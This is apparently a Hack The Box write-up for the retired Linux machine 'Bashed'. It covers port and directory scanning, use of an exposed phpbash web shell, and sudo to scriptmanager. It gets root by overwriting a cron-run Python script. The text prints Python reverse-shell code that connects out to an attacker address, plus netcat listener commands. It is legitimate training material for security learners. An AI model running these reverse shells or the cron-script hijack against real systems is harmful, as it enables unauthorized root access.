---
title: Bashed
date: 2026-11-28
summary: This machine allows us to use cron jobs to elevate our privileges to root.
tags:
  - Web security
  - Linux
  - crons
platform: Hack The Box
os: Linux
status: retired
published: true
eligibility_source: https://app.hackthebox.com/machines/Bashed
cover: images/logo.png
---
![[logo.png]]


<https://app.hackthebox.com/machines/Bashed>

## Overview

Bashed is an easy Linux machine focused on web fuzzing and locating exposed development files. After discovering a functional phpbash instance, access is gained as `www-data` and escalated to `scriptmanager` through sudo permissions. As direct crontab access is restricted, root escalation relies on identifying writable scripts executed by a root-owned scheduled task.
## Enumeration

### Nmap

```bash
cyb3rk1ng@kali$ nmap -p- --min-rate=1000 -oN nmap.txt 10.129.89.147
Starting Nmap 7.99 ( https://nmap.org ) at 2026-11-28 07:25 -0500
Nmap scan report for 10.129.89.147 (10.129.89.147)
Host is up (0.24s latency).
Not shown: 65534 closed tcp ports (reset)
PORT   STATE SERVICE
80/tcp open  http

Nmap done: 1 IP address (1 host up) scanned in 67.25 seconds
```

### Focused Scan

```bash
cyb3rk1ng@kali$ nmap -sCV -p80 --min-rate=1000 -oN nmap.focused 10.129.89.147
Starting Nmap 7.99 ( https://nmap.org ) at 2026-11-28 07:28 -0500
Stats: 0:00:07 elapsed; 0 hosts completed (1 up), 1 undergoing Service Scan
Service scan Timing: About 0.00% done
Nmap scan report for 10.129.89.147 (10.129.89.147)
Host is up (0.24s latency).

PORT   STATE SERVICE VERSION
80/tcp open  http    Apache httpd 2.4.18 ((Ubuntu))
|_http-server-header: Apache/2.4.18 (Ubuntu)
|_http-title: Arrexel's Development Site

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 13.37 seconds
```

Port 80 running Apache httpd 2.4.18

Also running a site titled Arrexel's Development Site

![[Pasted image 20261128144016.png]]


![[Pasted image 20261128143333.png]]
<!-- ![[images/nmap-results.png]] -->

### Directory Bruteforcing

Used gobuster to bruteforce for hidden directories.

```bash
cyb3rk1ng@kali$ gobuster dir -u http://10.129.89.147 -w /usr/share/wordlists/dirb/common.txt
===============================================================
Gobuster v3.8.2
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://10.129.89.147
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/wordlists/dirb/common.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.8.2
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
.htaccess            (Status: 403) [Size: 297]
.hta                 (Status: 403) [Size: 292]
.htpasswd            (Status: 403) [Size: 297]
css                  (Status: 301) [Size: 312] [--> http://10.129.89.147/css/]
dev                  (Status: 301) [Size: 312] [--> http://10.129.89.147/dev/]
fonts                (Status: 301) [Size: 314] [--> http://10.129.89.147/fonts/]
images               (Status: 301) [Size: 315] [--> http://10.129.89.147/images/]
index.html           (Status: 200) [Size: 7743]
js                   (Status: 301) [Size: 311] [--> http://10.129.89.147/js/]
php                  (Status: 301) [Size: 312] [--> http://10.129.89.147/php/]
server-status        (Status: 403) [Size: 301]
uploads              (Status: 301) [Size: 316] [--> http://10.129.89.147/uploads/]
Progress: 4613 / 4613 (100.00%)
===============================================================
Finished
===============================================================
```


<!-- Or use standard Markdown: ![Nmap results](images/nmap-results.png) -->


## Initial access

Upon visiting the /dev folder, got the listed phpbash.php shell that gave a web shell.![[Pasted image 20261128144159.png]]


Commands run on the web shell could easily execute.

![[Pasted image 20261129140202.png]]


### User flag

Easy to find, just navigated to the user arrexe's directory.

![[Pasted image 20261128144621.png]]


### Reverse Shell

To make this shell more stable, I set up a listener on my machine and then executed a Python reverse shell one-liner from Pentestmonkey. Tried many one-liners before this that didn't work.

```bash
python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.0.0.1",1234));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'
```

### Listener

```bash
cyb3rk1ng@kali$ nc -nlvp 1234
listening on [any] 1234 ...
connect to [10.10.14.243] from (UNKNOWN) [10.129.89.147] 41812
/bin/sh: 0: can't access tty; job control turned off
$ whoami
www-data
$ 
```


### Reverse Shell

User www-data could run `scriptmanager` without password.

```

```bash
www-data@bashed:/$ sudo -l
sudo -l
Matching Defaults entries for www-data on bashed:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User www-data may run the following commands on bashed:
    (scriptmanager : scriptmanager) NOPASSWD: ALL
www-data@bashed:/$ 
```

This means user www-data could run commands as user `scriptmanager `with sudo without a password.

### Switching user

Running

```bash
sudo -u scriptmanager /bin/bash
```

Landed me into user scriptmanager who had a access to the scripts folder user www-data couldn't access. `sudo -u` specifies the user. Running this command runs the bash command as the specified user.

The scripts folder had two files, test.py and test.txt. 



```bash
scriptmanager@bashed:/scripts$ ls -l
ls -l
total 8
-rw-r--r-- 1 scriptmanager scriptmanager 58 Dec  4  2017 test.py
-rw-r--r-- 1 root          root          12 Nov 29 04:14 test.txt
scriptmanager@bashed:/scripts$ ls -l
ls -l
total 8
-rw-r--r-- 1 scriptmanager scriptmanager 58 Dec  4  2017 test.py
-rw-r--r-- 1 root          root          12 Nov 29 04:15 test.txt
scriptmanager@bashed:/scripts$ 

```


## Privilege Escalation

The file test.py file creates/writes into the test.txt file every minute. I verified this by running `date` command on the content in that folder. This tells us there's probably a cron job set up to run the test.py script with root permissions. This is because the output(written file, test.txt) is owned by root. 

The most logical way to approach this was to change the content of the test.py file to a reverse shell that would give me root access.

```bash
scriptmanager@bashed:/scripts$ cat test.py
cat test.py
f = open("test.txt", "w")
f.write("testing 123!")
f.close
scriptmanager@bashed:/scripts$ 

```


Tried editing the file using vi but it couldn't work, so I used the heredocs (EOF) to replace the current content with a python reverse shell code.

```bash
cat > /scripts/test.py <<'EOF'
import socket
import subprocess
import os

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect(("10.10.14.243", 1234))

os.dup2(s.fileno(), 0)
os.dup2(s.fileno(), 1)
os.dup2(s.fileno(), 2)

subprocess.call(["/bin/sh", "-i"])
EOF
```


```bash
scriptmanager@bashed:/scripts$ cat test.py
cat test.py
import socket
import subprocess
import os

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect(("10.10.14.243", 1234))

os.dup2(s.fileno(), 0)
os.dup2(s.fileno(), 1)
os.dup2(s.fileno(), 2)

subprocess.call(["/bin/sh", "-i"])
scriptmanager@bashed:/scripts$ 

```


### Root flag

I set up netcat to listen to the run cron job and captured a reverse connection which gave me root access.

![[Pasted image 20261129144038.png]]

## Fixes

To address this privilege escalation vector is to stop root from executing code that a less-privileged user can change.

## What I learned

I tried a couple of reverse-shells exploits that didn't work. Finally, the Python one-liner worked. It's worth trying a couple before giving on the reverse connection. Either way, you have to achieve the reverse connection to exploit the machine.

The test.py file was owned by the scriptmanager but the output was a root-owned file. Ownership of the files do not dictate with whose permission the file will run as.

`date` command is useful when checking the a cron's scheduled timeline.

Happy Hacking!!
